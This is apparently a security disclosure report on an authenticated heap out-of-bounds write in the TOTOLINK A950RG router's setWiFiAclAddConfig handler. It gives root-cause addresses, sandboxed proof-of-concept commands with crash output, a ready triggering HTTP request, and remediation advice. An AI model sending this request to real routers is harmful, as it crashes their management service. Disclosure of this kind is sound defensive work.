# Report 06 — setWiFiAclAddConfig comment Heap Memory Corruption (A950RG)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | A950RG |
| Firmware | V4.1.2cu.5268_B20221104 |
| SHA-256 | `fcf25f006f30575abb7356f0dd4325c4c952bd77f76b98166fbeb0de6c3d2c4f` |
| Binary | `/lib/cste_modules/wireless.so` |
| Function | `wireless.so:setWiFiAclAddConfig` |
| CWE | CWE-787 |
| Auth required | Yes — valid web session |
| CVSS 3.1 | 4.9 — AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H (MEDIUM) |
| Firmware download | https://www.totolink.tw/support_view/A950RG |

## Summary

`wireless.so:setWiFiAclAddConfig` reads the request field `comment` and, whenever its length is 20 bytes or more, writes a zero halfword at the fixed address `comment + 0x28`, i.e. past the end of a 20-byte string. Because `comment` points into the heap-allocated cJSON request tree, this write lands in the next parsed JSON item. With a 20-byte comment followed by a nested JSON property, the write clears the low 16 bits of that item's `child` pointer; when the request tree is freed, the vendor `cJSON_Delete` follows the corrupted pointer and the process crashes. An authenticated attacker can therefore corrupt heap memory and crash the management service.

## Root Cause

### Vulnerability — fixed-offset write past the `comment` string

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setting/setWiFiAclAddConfig", ..., "comment":"<20 bytes>", "<nested>":{...}}
  -> comment (attacker-controlled, heap string inside the cJSON tree)
  -> wireless.so:setWiFiAclAddConfig (Ghidra 0x16ecc)
  -> strlen(comment) >= 0x14                (0x172a8)
  -> *(uint16_t *)(comment + 0x28) = 0      (0x172c0)  <- out-of-bounds heap write
  -> next cJSON item's child pointer corrupted (e.g. 0x55572780 -> 0x55570000)
  -> cJSON_Delete() dereferences it -> SIGSEGV
```

- The write offset (`+0x28`) does not depend on the actual string length, so any comment of 20+ bytes writes outside the string buffer.
- With the vendor cJSON allocator, the item following a 20-byte `comment` starts at `comment + 0x20`; its `child` field (`item + 8`) is exactly the written address.
- The web UI (`web_cste/wireless/acl.asp`) limits the comment to 20 characters on the client side only and posts `setting/setWiFiAclAddConfig` with a session token; the topic is not token-exempt.

## PoC

### Environment

- Vendor firmware rootfs executed under QEMU user-mode in a disposable, rootless sandbox.
- The vulnerable handler is invoked directly from the exact vendor module, with request and AP-MIB APIs backed by test fixtures.
- Loopback-only / private network namespace; no physical or internet-facing router was contacted.

The harness parses a complete request-shaped JSON body with the vendor `/lib/libcjson.so`, then calls the vendor handler and frees the tree with the vendor `cJSON_Delete`.

### Step 1 — Control: 19-byte comment + nested property

```sh
python3 poc/repro_acl_comment_heap_oob_qemu.py 19 nested
```

The write lands in a null field; `cJSON_Delete` returns normally.

### Step 2 — Control: 20-byte comment, no nested property

```sh
python3 poc/repro_acl_comment_heap_oob_qemu.py 20
```

The write hits a null `child` pointer of the scalar `addEffect` item; `cJSON_Delete` returns normally.

### Step 3 — Corruption: 20-byte comment + nested property

```sh
python3 poc/repro_acl_comment_heap_oob_qemu.py 20 nested
```

```
extra.child: 0x55572780 -> 0x55570000
handler returns; cJSON_Delete -> SIGSEGV
```

### Request shape

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json
Cookie: SESSION_ID=<valid-session>

{"topicurl":"setting/setWiFiAclAddConfig","token":"<valid-session>","macAddress":"00:11:22:33:44:55","comment":"AAAAAAAAAAAAAAAAAAAA","extra":{"k":"v"},"addEffect":"1","wifiIdx":"0"}
```

### Oracle scripts

| File | Purpose |
|---|---|
| `poc/repro_acl_comment_heap_oob_qemu.py` | Exact-module + exact-cJSON harness (modes above) |
| `poc/a950rg_acl_harness.c`, `poc/a950rg_acl_fixture.c` | Harness and fixture sources |

## Impact

- Out-of-bounds heap write controlled by request content; corruption of parser structures.
- Denial of service: the management service crashes when the request is freed.

**Preconditions:** valid web session; access to the management interface.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode, isolated sandbox (exact vendor module) |
| Reproduction level | Handler-level (direct invocation of the vulnerable function) |
| Full HTTP path | Not demonstrated |
| Network isolation | Loopback-only / private namespace |
| Controls | 19-byte comment and 20-byte comment without nested property free normally |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `poc/repro_acl_comment_heap_oob_qemu.py` |

## Limitations

- Reproduced at handler level; the request was not delivered end-to-end through lighttpd, the CGI dispatcher and the backend service, so it was not shown that the real backend preserves the JSON field order and frees the same tree.
- Code execution was not demonstrated; the demonstrated impact is a crash.
- Behaviour on a physical device was not verified.

## Remediation

1. Remove the fixed-offset write; truncate by writing the terminator inside a correctly sized local copy (e.g. `snprintf(local, sizeof(local), "%s", comment)`).
2. Enforce the 20-character comment limit on the server side and reject longer values.
3. Restrict the management interface to trusted networks.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
